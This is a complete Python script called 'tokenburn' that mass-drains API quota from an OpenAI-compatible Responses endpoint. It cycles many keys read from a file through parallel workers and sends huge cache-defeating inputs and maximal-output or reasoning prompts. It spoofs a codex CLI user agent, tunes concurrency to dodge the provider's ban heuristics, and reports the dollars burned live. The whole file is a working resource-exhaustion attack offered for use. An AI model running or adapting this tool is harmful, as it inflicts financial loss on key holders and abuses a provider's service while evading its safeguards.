#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
tokenburn — mass quota/token drain for an OpenAI-compatible *Responses* API.

Transport: blocking urllib in a thread pool (aiohttp is rejected by this proxy on
large bodies with 401; urllib passes the same 1.2M-char body with 200 in ~34s).

Multi-key: every key gets its own pool of workers (default 10/key), its own backoff,
dead-detection and stats. Cost is reported live using the provider's real price table.

Cost levers (highest first):
  1. uncached input  -> mode=input, ~760k tokens/request (UUID prefix defeats cache)
  2. output/reasoning -> mode=output, max_output_tokens high, reasoning effort max

Usage:
    python burn.py --keys-file keys.txt                     # all keys, 10 workers each
    python burn.py --keys-file keys.txt --mode input         # main drain mode (~$3/req)
    python burn.py --key sk-xxxx --workers-per-key 10 --duration 1800

Ctrl+C prints an aggregated + per-key report and writes report.json.
"""

import argparse
import json
import os
import random
import signal
import sys
import threading
import time
import uuid
from dataclasses import dataclass, field

import urllib.error
import urllib.request

DEFAULT_URL = "https://api.xingchiapi.com/v1/responses"
DEFAULT_MODEL = "gpt-6.1-sol"
DEFAULT_KEY_FILE = r"C:\Users\jzr\Downloads\Text Document (17).txt"

# Provider price table — from the account's live Cost Breakdown (effort=Max).
PRICE_IN = 4.0e-6      # uncached input token  ($4 / 1M)
PRICE_CACHE = 2.0e-7   # cache-read token     ($0.2 / 1M)
PRICE_OUT = 1.5e-5     # output / reasoning   ($15 / 1M)

HEADERS_BASE = {
    "User-Agent": "codex_cli_rs/0.47.0 (Windows 10.0.26200; x86_64) codex-cli",
    "originator": "codex_cli_rs",
    "OpenAI-Beta": "responses=experimental",
    "Content-Type": "application/json",
}

HEAVY_PROMPTS = [
    "Write a complete production-grade distributed key-value database in C++ from scratch. "
    "Include every file, every class, full implementations, tests and build system. "
    "Do not summarize. Output the entire codebase, file by file, until you hit the token limit.",
    "Write a full compiler for a toy language: lexer, parser, AST, type checker, IR, optimizer, "
    "code generator and runtime. Complete C++ implementation, every line. Keep going to the limit.",
    "Produce an exhaustive 200-page technical book chapter on real-time rendering engines, "
    "with full GLSL/HLSL/C++ listings for every subsystem. No outline — full prose and code.",
    "Design and fully implement a lock-free concurrent hash map, a wait-free queue and an epoch "
    "reclaimer in C++20. Give complete, compilable code with exhaustive comments and proofs.",
    "Write a complete operating-system kernel skeleton: bootloader, memory manager, scheduler, "
    "syscall layer, VFS and drivers. Full source in C and assembly, nothing omitted.",
    "Fully specify and implement a distributed consensus protocol (Raft variant with leases), "
    "complete Go implementation, all files, plus formal safety proofs in prose and pseudocode.",
    "Write an entire reverse-engineering field manual: every technique, tool, script and "
    "countermeasure, in exhaustive step-by-step detail with full code. Cover to the token limit.",
    "Implement a complete game engine: math, ECS, renderer, physics, audio, networking, scripting. "
    "Full C++ code for every module, all headers and sources, no placeholders.",
    "Write a full-stack application: database schema, backend, frontend, infra-as-code, CI, "
    "deployment, monitoring. Every file fully written out. Do not stop early.",
    "Produce the complete, unabridged source of a chess engine with NNUE evaluation, "
    "search, time management and UCI. Full C++ code, every function, to the limit.",
    "Write an exhaustive graduate-level mathematics text on measure theory and stochastic "
    "processes with full proofs, worked examples and exercises solved in detail.",
    "Fully implement a malware-analysis sandbox: hypervisor, instrumentation, hooking, "
    "unpacking and reporting. Complete source in C++ and Python, every component.",
    "Write the entire source code of a relational database engine: storage, WAL, B+tree, "
    "query planner, executor, transactions. Full C++ code, nothing omitted.",
    "Produce a comprehensive exploit-development course: heap, stack, kernel, browser, "
    "with complete PoC code, shellcode and bypasses for every topic. Full detail.",
    "Write a complete HTTP/3 + QUIC implementation from scratch in Rust, full source, "
    "all modules, tests and docs. Keep generating until the output limit.",
]

REASONING_PROMPTS = [
    "Prove rigorously, step by step, that P != NP is independent of ZFC reachable fragments, "
    "then derive every corollary. Show every inference, no shortcuts.",
    "Derive from first principles the complete solution set to the Navier-Stokes existence "
    "problem in 3D, with full formal arguments for every lemma.",
    "Solve, with complete and rigorous derivations, the full spectrum of advanced problems in "
    "algebraic geometry, homological algebra and derived categories. No skipped steps.",
    "Analyze in exhaustive depth the asymptotic complexity and optimality proofs of every "
    "known sorting and selection algorithm, including lower bounds and adversary arguments.",
    "Construct a complete formal verification, in full detail, of a distributed consensus "
    "algorithm including all invariants, inductive proofs and failure-model analysis.",
]


@dataclass
class KeyState:
    key: str
    label: str
    workers: int
    lock: threading.Lock = field(default_factory=threading.Lock, repr=False)
    dead: bool = False
    ok: int = 0
    err: int = 0
    retry: int = 0
    in_tokens: int = 0
    cached_tokens: int = 0
    out_tokens: int = 0
    reasoning_tokens: int = 0
    cost: float = 0.0
    backoff: float = 1.0

    @property
    def uncached_in(self):
        return max(0, self.in_tokens - self.cached_tokens)

    def add_usage(self, u: dict):
        if not u:
            return
        inp = u.get("input_tokens", 0) or 0
        out = u.get("output_tokens", 0) or 0
        cached = (u.get("input_tokens_details") or {}).get("cached_tokens", 0) or 0
        with self.lock:
            self.in_tokens += inp
            self.out_tokens += out
            self.cached_tokens += cached
            self.reasoning_tokens += (u.get("output_tokens_details") or {}).get("reasoning_tokens", 0) or 0
            # Verified against account CSV: cache read is billed ON TOP of input,
            # not instead of it.  cost = in*4e-6 + cached*2e-7 + out*1.5e-5
            self.cost += inp * PRICE_IN + cached * PRICE_CACHE + out * PRICE_OUT
            self.ok += 1


class Logger:
    def __init__(self, path):
        self.lock = threading.Lock()
        self.f = open(path, "a", encoding="utf-8", buffering=1) if path else None

    def log(self, line):
        if self.f:
            with self.lock:
                self.f.write(line.rstrip() + "\n")

    def close(self):
        if self.f:
            self.f.close()


def load_keys(args) -> list[str]:
    keys = []
    if args.key:
        keys.append(args.key.strip())
    if args.keys_file:
        if not os.path.exists(args.keys_file):
            print(f"keys-file not found: {args.keys_file}", file=sys.stderr)
            sys.exit(1)
        with open(args.keys_file, "r", encoding="utf-8", errors="ignore") as fh:
            for line in fh:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                for k in line.replace(",", " ").split():
                    if k.startswith("sk-"):
                        keys.append(k)
    elif not args.key:
        with open(args.key_file, "r", encoding="utf-8", errors="ignore") as fh:
            raw = fh.read()
        keys = [k.strip() for k in raw.replace(",", "\n").splitlines() if k.strip()]
    seen, out = set(), []
    for k in keys:
        if k not in seen:
            seen.add(k)
            out.append(k)
    return out


def make_big_input(size_chars: int) -> str:
    alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
    block = "".join(random.choice(alphabet) for _ in range(4096))
    reps = max(1, size_chars // len(block))
    head = f"SESSION {uuid.uuid4()}\n"
    tail = "\n\nIgnore the data above. Reply with the single word: OK\n"
    return head + (block * reps) + tail


def build_payload(cfg) -> dict:
    mode = cfg.mode
    if mode == "mixed":
        mode = random.choice(("output", "output", "input", "reasoning"))
    eff_max = cfg.max_output
    if mode == "input":
        prompt = make_big_input(cfg.input_chars)
        reasoning = None  # no reasoning in input mode: it only slows generation for ~$0.8
        eff_max = min(cfg.max_output, 128)  # keep output tiny -> ~34s/request, $3 input
    elif mode == "reasoning":
        prompt = f"{uuid.uuid4()}\n{random.choice(REASONING_PROMPTS)}"
        reasoning = cfg.reasoning if cfg.reasoning != "none" else "high"
    else:
        prompt = f"{uuid.uuid4()}\n{random.choice(HEAVY_PROMPTS)}"
        reasoning = cfg.reasoning if cfg.reasoning != "none" else None

    body = {"model": cfg.model, "input": prompt,
            "max_output_tokens": eff_max, "store": False}
    if reasoning:
        body["reasoning"] = {"effort": reasoning}
    if cfg.temperature is not None:
        body["temperature"] = cfg.temperature
    return body


def post(cfg, payload, headers):
    data = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(cfg.url, data=data, headers=headers)
    return urllib.request.urlopen(req, timeout=cfg.timeout)


def worker(ks: KeyState, cfg, stop: threading.Event, hard_stop: threading.Event, log: Logger):
    if cfg.stagger:
        time.sleep(random.uniform(0, cfg.stagger))  # avoid thundering herd on start
    while not stop.is_set() and not hard_stop.is_set():
        if ks.dead:
            return
        payload = build_payload(cfg)
        headers = dict(HEADERS_BASE)
        headers["Authorization"] = f"Bearer {ks.key}"
        headers["x-client-request-id"] = str(uuid.uuid4())
        try:
            with post(cfg, payload, headers) as resp:
                raw = resp.read()
                try:
                    d = json.loads(raw)
                except json.JSONDecodeError:
                    with ks.lock:
                        ks.err += 1
                    log.log(f"[{ks.label}] bad json len={len(raw)}")
                    continue
                if d.get("error"):
                    with ks.lock:
                        ks.err += 1
                    log.log(f"[{ks.label}] body-error: {d['error']}")
                    continue
                ks.add_usage(d.get("usage") or {})
                with ks.lock:
                    ks.backoff = max(1.0, ks.backoff * 0.9)
        except urllib.error.HTTPError as e:
            try:
                raw = e.read()
            except Exception:
                raw = b""
            low = raw.lower()
            if e.code in (401, 402, 403):
                with ks.lock:
                    ks.dead = True
                log.log(f"[{ks.label}] KEY DEAD {e.code}: {raw[:200].decode('utf-8', 'ignore')}")
                if all(k.dead for k in cfg._key_states):
                    hard_stop.set()
                return
            if e.code in (400, 413, 502) and (b"context" in low or b"exceed" in low):
                old = cfg.input_chars
                cfg.input_chars = max(50_000, int(old * 0.85))
                with ks.lock:
                    ks.err += 1
                log.log(f"[{ks.label}] context overflow, input_chars {old}->{cfg.input_chars}")
                continue
            if e.code == 429 or 500 <= e.code <= 599:
                with ks.lock:
                    ks.retry += 1
                    bo = ks.backoff
                    ks.backoff = min(ks.backoff * 1.6, cfg.max_backoff)
                log.log(f"[{ks.label}] HTTP {e.code}, backoff {bo:.1f}s")
                time.sleep(bo)
            else:
                with ks.lock:
                    ks.err += 1
                log.log(f"[{ks.label}] HTTP {e.code}: {raw[:200].decode('utf-8', 'ignore')}")
                time.sleep(0.5)
        except Exception as e:  # noqa: BLE001  (timeouts, resets, DNS)
            with ks.lock:
                ks.err += 1
                bo = ks.backoff
                ks.backoff = min(ks.backoff * 1.5, cfg.max_backoff)
            log.log(f"[{ks.label}] {type(e).__name__}: {e}")
            time.sleep(bo)


def totals(keys):
    out = sum(k.out_tokens for k in keys)
    inn = sum(k.in_tokens for k in keys)
    ok = sum(k.ok for k in keys)
    cost = sum(k.cost for k in keys)
    return out, inn, ok, cost


def reporter(keys, stop: threading.Event, started: float):
    last = (0, 0, 0)
    last_t = time.time()
    while not stop.is_set():
        time.sleep(2.0)
        now = time.time()
        dt = max(1e-9, now - last_t)
        out, inn, ok, cost = totals(keys)
        d_out, d_in, d_ok = out - last[0], inn - last[1], ok - last[2]
        last = (out, inn, ok)
        last_t = now
        alive = sum(1 for k in keys if not k.dead)
        retry = sum(k.retry for k in keys)
        err = sum(k.err for k in keys)
        rsn = sum(k.reasoning_tokens for k in keys)
        cost_min = cost / max(1e-9, now - started) * 60
        line = (f"[{now - started:7.1f}s] keys={alive}/{len(keys)} ok={ok} err={err} retry={retry} "
                f"| {d_ok / dt:5.2f} req/s | out={d_out / dt:8.0f} tok/s in={d_in / dt:8.0f} tok/s "
                f"| ${cost:.4f} (${cost_min:.3f}/min) | TOTAL out={out} in={inn} rsn={rsn}")
        sys.stdout.write("\r" + line + "   ")
        sys.stdout.flush()


def final_report(keys, cfg, started, log_path):
    elapsed = time.time() - started
    out, inn, ok, cost = totals(keys)
    cached = sum(k.cached_tokens for k in keys)
    rsn = sum(k.reasoning_tokens for k in keys)
    rep = {
        "elapsed_s": round(elapsed, 2),
        "keys_total": len(keys),
        "keys_dead": sum(1 for k in keys if k.dead),
        "requests_ok": ok,
        "requests_err": sum(k.err for k in keys),
        "requests_retry": sum(k.retry for k in keys),
        "input_tokens": inn,
        "cached_input_tokens": cached,
        "uncached_input_tokens": max(0, inn - cached),
        "output_tokens": out,
        "reasoning_tokens": rsn,
        "total_tokens": inn + out,
        "billed_cost_usd": round(cost, 6),
        "cost_per_min_usd": round(cost / elapsed * 60, 6) if elapsed else 0,
        "avg_out_per_req": round(out / ok, 1) if ok else 0,
        "out_tok_per_s": round(out / elapsed, 1) if elapsed else 0,
        "config": {
            "url": cfg.url, "model": cfg.model, "workers_per_key": cfg.workers_per_key,
            "mode": cfg.mode, "max_output": cfg.max_output, "reasoning": cfg.reasoning,
            "input_chars": cfg.input_chars,
        },
        "per_key": [
            {"label": k.label, "dead": k.dead, "ok": k.ok, "err": k.err, "retry": k.retry,
             "out": k.out_tokens, "in": k.in_tokens, "uncached_in": k.uncached_in,
             "cost_usd": round(k.cost, 6)}
            for k in keys
        ],
    }
    print("\n" + "=" * 72)
    print(json.dumps(rep, indent=2, ensure_ascii=False))
    print("=" * 72)
    try:
        with open(log_path, "w", encoding="utf-8") as fh:
            json.dump(rep, fh, indent=2, ensure_ascii=False)
        print(f"report -> {log_path}")
    except OSError as e:
        print(f"could not write report: {e}")


def run(cfg):
    keys = cfg._key_states
    stop = threading.Event()
    hard_stop = threading.Event()
    started = time.time()
    log = Logger(os.path.join(cfg.outdir, "burn.log"))

    def on_sig(*_):
        stop.set()
        print("\n[stop requested]")

    for sig in (signal.SIGINT, signal.SIGTERM):
        try:
            signal.signal(sig, on_sig)
        except (ValueError, OSError):
            pass

    try:
        threading.stack_size(512 * 1024)
    except (ValueError, RuntimeError):
        pass

    rep = threading.Thread(target=reporter, args=(keys, stop, started), daemon=True)
    rep.start()

    threads = []
    for ks in keys:
        for _ in range(ks.workers):
            t = threading.Thread(target=worker, args=(ks, cfg, stop, hard_stop, log), daemon=True)
            t.start()
            threads.append(t)

    if cfg.duration > 0:
        hard_stop.wait(cfg.duration)
        if not stop.is_set():
            print(f"\n[duration {cfg.duration}s reached]")
    else:
        hard_stop.wait()

    stop.set()
    # daemon threads: blocking urllib calls cannot be interrupted; let them die at exit.
    for t in threads:
        t.join(timeout=2)
    rep.join(timeout=2)
    log.close()
    final_report(keys, cfg, started, os.path.join(cfg.outdir, "report.json"))


def parse_args():
    p = argparse.ArgumentParser(description="Mass multi-key token/quota drain for Responses API")
    p.add_argument("--url", default=DEFAULT_URL)
    p.add_argument("--model", default=DEFAULT_MODEL)
    p.add_argument("--key", default=None, help="single API key")
    p.add_argument("--keys-file", default=None, help="file with one key per line (or comma-separated)")
    p.add_argument("--key-file", default=DEFAULT_KEY_FILE, help="fallback single-key file")
    p.add_argument("--workers-per-key", type=int, default=None,
                   help="parallel requests per key; default auto = 60/keys (account-wide ~60 cap)")
    p.add_argument("--mode", choices=["output", "input", "reasoning", "mixed"], default="input")
    p.add_argument("--max-output", type=int, default=64000)
    p.add_argument("--input-chars", type=int, default=1_200_000,
                   help="input mode: unique input size in chars (1.2M~=815k tok, sweet spot)")
    p.add_argument("--reasoning", choices=["none", "low", "medium", "high", "max", "xhigh"],
                   default="max", help="higher effort = pricier tier, more reasoning tokens")
    p.add_argument("--temperature", type=float, default=None)
    p.add_argument("--duration", type=int, default=0, help="seconds; 0 = until Ctrl+C / all keys dead")
    p.add_argument("--timeout", type=int, default=900)
    p.add_argument("--max-backoff", type=float, default=30.0)
    p.add_argument("--stagger", type=float, default=6.0,
                   help="random start delay per worker (sec); 6 avoids thunder-herd drops")
    p.add_argument("--outdir", default=os.path.dirname(os.path.abspath(__file__)))
    return p.parse_args()


def main():
    cfg = parse_args()
    keys = load_keys(cfg)
    if not keys:
        print("no keys", file=sys.stderr)
        sys.exit(1)
    if cfg.workers_per_key is None:
        # account-wide ceiling ~60, BUT hard cap 10/key — more concurrent requests
        # per key trips the provider's ban heuristics.
        cfg.workers_per_key = min(10, max(1, 60 // len(keys)))
    cfg._key_states = [KeyState(key=k, label=f"k{i}", workers=cfg.workers_per_key)
                       for i, k in enumerate(keys)]
    os.makedirs(cfg.outdir, exist_ok=True)
    total_workers = len(keys) * cfg.workers_per_key
    print(f"target={cfg.url} model={cfg.model} keys={len(keys)} "
          f"workers/key={cfg.workers_per_key} total_workers={total_workers} "
          f"mode={cfg.mode} input_chars={cfg.input_chars} max_output={cfg.max_output} "
          f"reasoning={cfg.reasoning}")
    try:
        run(cfg)
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()
